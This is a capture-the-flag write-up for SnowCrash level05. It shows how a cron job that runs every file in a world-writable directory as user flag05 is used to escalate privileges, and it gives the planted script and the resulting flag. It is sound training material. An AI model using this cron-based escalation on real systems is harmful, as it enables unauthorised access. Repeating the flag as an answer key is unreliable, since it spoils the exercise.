# Abstract


***

# Steps

## Initial indications

```shell
level05@SnowCrash:~$ ls -lah
total 12K
dr-xr-x---+ 1 level05 level05  100 Mar  5  2016 .
d--x--x--x  1 root    users    340 Aug 30  2015 ..
-r-x------  1 level05 level05  220 Apr  3  2012 .bash_logout
-r-x------  1 level05 level05 3.5K Aug 30  2015 .bashrc
-r-x------  1 level05 level05  675 Apr  3  2012 .profile
level05@SnowCrash:~$ find / -user flag05 -print 2>/dev/null
/usr/sbin/openarenaserver
/rofs/usr/sbin/openarenaserver
```
There is no file to explore in the home folder, but the `find` commands shows that there is a file `/usr/sbin/openarenaserver` that is owned by user _flag05_.

`/rofs` is a read-only filesystem that allows you to create a read-only mountpoint of a read-write directory on your system.[[xxx]](https://launchpad.net/ubuntu/trusty/+package/rofs), [[ccc]](https://manpages.ubuntu.com/manpages/trusty/man1/rofs.1.html)

## Further indications

In addition, upon login we are greeted by message: `You have new mail.`.
checking `/var/mail` shows file `level05`, which contains a cronjob that executes 
```shell
/usr/sbin/openarenaserver
*/2 * * * * su -c "sh /usr/sbin/openarenaserver" - flag05
```

This means, that there is a job, that runs every second minute [xxx](https://crontab.guru/every-2-minutes) and runs the script we previously discovered (`-c` "sh /usr/sbin/openarenaserver") as user _flag05_ (`su [...] flag05`) with the respective environment of that user (`-`). [[xxxxx]](https://man7.org/linux/man-pages/man1/su.1.html), [[yyyyy]](https://linoxide.com/understand-linux-su-command-function-with-example/)

Therefore let us take a closer look at the script file.

```shell
level05@SnowCrash:~$ ls -lah /usr/sbin/openarenaserver
-rwxr-x---+ 1 flag05 flag05 94 Mar  5  2016 /usr/sbin/openarenaserver
```

When having a closer look at the file `/usr/sbin/openarenaserver` we can see that it is owned by the user _flag05_, but not with the suid bit. So we can't run this file directly as _flag05_ when logged in as _level05_. The previously mentioned cronjob on the other hand executes the script directly as user _flag05_. Further investigation on the content of the script will be necessary.

## Script analysis

```shell
#!/bin/sh

for i in /opt/openarenaserver/* ; do
        (ulimit -t 5; bash -x "$i")
        rm -f "$i"
done
```

Check content and permissions on `/opt/openarenaserver/*` with `ls -lah`
```shell
drwxrwxr-x+ 2 root root  40 Dec  1 02:31 openarenaserver
```

With that we can now create a bash script that executes 'getflag' as *flag05* in `/opt/openarenaserver`, i.e.

```shell
getflag > /tmp/flag.txt
```

After the cron job executed, we can have a look at the content of the created file:

`cat /tmp/flag.txt`

`viuaaale9huek52boumoomioc`



# Resources

https://www.cherryservers.com/blog/how-to-use-cron-to-automate-linux-jobs-on-ubuntu-20-04

https://superuser.com/questions/306163/what-is-the-you-have-new-mail-message-in-linux-unix

Script Analysis:

https://man7.org/linux/man-pages/man3/ulimit.3.html

https://man7.org/linux/man-pages/man1/bash.1.html

https://explainshell.com/explain/1/su

https://man7.org/linux/man-pages/man1/su.1.html

https://linoxide.com/understand-linux-su-command-function-with-example/

https://www.folkstalk.com/2022/09/difference-between-su-and-su-with-code-examples.html

Cron:

https://serverfault.com/questions/78159/what-could-cause-permission-denied-for-command-crontab-e

File Permissions:

https://unix.stackexchange.com/questions/228925/how-do-you-set-the-t-bit

https://docs.oracle.com/cd/E19120-01/open.solaris/819-3321/secfile-69/index.html


# Appendix